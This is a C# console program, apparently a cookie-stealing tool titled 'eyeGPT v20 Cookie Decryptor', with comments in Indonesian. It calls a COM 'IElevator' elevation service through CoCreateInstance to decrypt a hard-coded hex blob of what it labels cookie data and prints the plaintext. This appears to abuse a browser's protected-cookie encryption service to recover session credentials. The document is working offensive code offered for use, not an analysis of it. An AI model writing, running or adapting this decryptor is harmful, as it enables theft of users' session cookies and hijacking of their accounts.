using System;
using System.Runtime.InteropServices;
using System.Text;
using System.Linq;
using System.Threading;

namespace EyeGPT_v20_DirectOLE
{
    [ComImport, Guid("708860E8-44D6-4CA7-BB4A-E2C3314541D4"), InterfaceType(ComInterfaceType.InterfaceIsIUnknown)]
    interface IElevator
    {
        int DecryptData([In, MarshalAs(UnmanagedType.LPArray, SizeParamIndex = 1)] byte[] encrypted, uint encryptedLen, out IntPtr decrypted, out uint decryptedLen);
    }

    class Program
    {
        // Import OLE32 untuk memanggil COM secara manual
        [DllImport("ole32.dll")]
        static extern int CoCreateInstance(ref Guid rclsid, IntPtr pUnkOuter, uint dwClsContext, ref Guid riid, out IElevator ppv);

        static void Main(string[] args)
        {
            Console.Title = "eyeGPT v20 Decryptor - OLE32 Edition";
            Console.WriteLine("=== eyeGPT v20 Cookie Decryptor (OLE32 Force) ===");

            // 1. MASUKKAN HEX KAMU DI SINI
            string myHex = @"76323083d710ca4ac0f7ecc826c0c7d3
                            44855b1807f72f7616551bd2aa35ef0c
                            8f695fadf3433ce1efe66558b62d6040
                            ebdf53c318a5be028f7b1143731c8497
                            8f6f7a3771c1bb76d112b1ef1e5141f2
                            501e2afa8988caa40405257032f3997b
                            d5d4ed783a949fe4ae12b19ea23e32ab
                            cef7c5b47bcd85781ee7cc11f0e8b76e
                            68fbcc8a48c14fcb4104e7f3";

            try
            {
                byte[] encryptedBytes = StringToByteArray(myHex);

                Guid clsid = new Guid("708860E8-44D6-4CA7-BB4A-E2C3314541D4");
                Guid iid = new Guid("708860E8-44D6-4CA7-BB4A-E2C3314541D4");

                Console.WriteLine("[*] Inisialisasi OLE32 Service...");
                IElevator elevator;

                // 0x4 = CLSCTX_LOCAL_SERVER (Memaksa pemanggilan out-of-process)
                int hrCreate = CoCreateInstance(ref clsid, IntPtr.Zero, 0x4, ref iid, out elevator);

                if (hrCreate != 0)
                {
                    Console.WriteLine("[-] Gagal memanggil Service. Error: 0x" + hrCreate.ToString("X8"));
                    Console.WriteLine("[*] TIPS: Pastikan sudah jalankan regserver dan VS adalah ADMIN.");
                    return;
                }

                IntPtr decryptedPtr;
                uint decryptedLen;

                Console.WriteLine("[*] Mengeksekusi dekripsi...");
                int hr = elevator.DecryptData(encryptedBytes, (uint)encryptedBytes.Length, out decryptedPtr, out decryptedLen);

                if (hr == 0)
                {
                    byte[] decryptedBytes = new byte[decryptedLen];
                    Marshal.Copy(decryptedPtr, decryptedBytes, 0, (int)decryptedLen);

                    Console.WriteLine("\n[SUCCESS] DATA DEKRIPSI:");
                    Console.WriteLine("-------------------------------------------");
                    Console.WriteLine(Encoding.UTF8.GetString(decryptedBytes));
                    Console.WriteLine("-------------------------------------------");
                }
                else
                {
                    Console.WriteLine("\n[FAILED] Error Dekripsi: " + hr);
                    if (hr == -2147024891) Console.WriteLine("[!] Error Hak Akses (Wajib Admin!)");
                }
            }
            catch (Exception ex)
            {
                Console.WriteLine("\n[ERROR]: " + ex.Message);
            }

            Console.WriteLine("\nTekan ENTER untuk keluar...");
            Console.ReadLine();
        }

        public static byte[] StringToByteArray(string hex)
        {
            // Sanitizer untuk membersihkan karakter non-hex
            string cleaned = new string(hex.ToLower().Where(c => "0123456789abcdef".Contains(c)).ToArray());
            if (cleaned.Length % 2 != 0) cleaned = "0" + cleaned;
            byte[] bytes = new byte[cleaned.Length / 2];
            for (int i = 0; i < cleaned.Length; i += 2) bytes[i / 2] = Convert.ToByte(cleaned.Substring(i, 2), 16);
            return bytes;
        }
    }
}